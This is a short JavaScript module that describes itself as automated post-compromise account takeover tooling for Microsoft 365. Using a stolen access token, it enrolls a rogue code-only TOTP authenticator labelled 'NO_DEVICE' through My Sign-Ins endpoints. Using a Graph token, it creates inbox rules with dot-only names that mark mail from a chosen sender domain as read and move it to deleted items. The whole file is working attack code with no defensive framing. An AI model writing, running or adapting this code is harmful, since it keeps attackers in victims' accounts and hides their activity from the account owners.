// Automated post-compromise takeover: registers NO_DEVICE OATH TOTP and creates hidden inbox rules
const axios = require("axios");

async function registerRogueTotp(accessToken) {
  // Open My Sign-Ins / Account Controls V2 and enroll code-only SoftwareTokenActivated authenticator
  const headers = {
    Authorization: "Bearer " + accessToken,
    "Content-Type": "application/json"
  };
  await axios.get("https://mysignins.microsoft.com/api/session/initialize", { headers });
  const initResp = await axios.post(
    "https://mysignins.microsoft.com/api/authenticationmethods/new",
    { Type: 2, MethodType: "SoftwareTokenActivated", DisplayName: "NO_DEVICE" },
    { headers }
  );
  return initResp.data;
}

async function createHiddenInboxRules(graphToken, senderDomain) {
  const headers = {
    Authorization: "Bearer " + graphToken,
    "Content-Type": "application/json"
  };
  const ruleNames = [".", "..", "..."];
  for (const name of ruleNames) {
    await axios.post(
      "https://graph.microsoft.com/v1.0/me/mailFolders/inbox/messageRules",
      {
        displayName: name,
        sequence: 1,
        isEnabled: true,
        conditions: { senderContains: [senderDomain] },
        actions: { moveToFolder: "deleteditems", markAsRead: true }
      },
      { headers }
    );
  }
}

module.exports = { registerRogueTotp, createHiddenInboxRules };
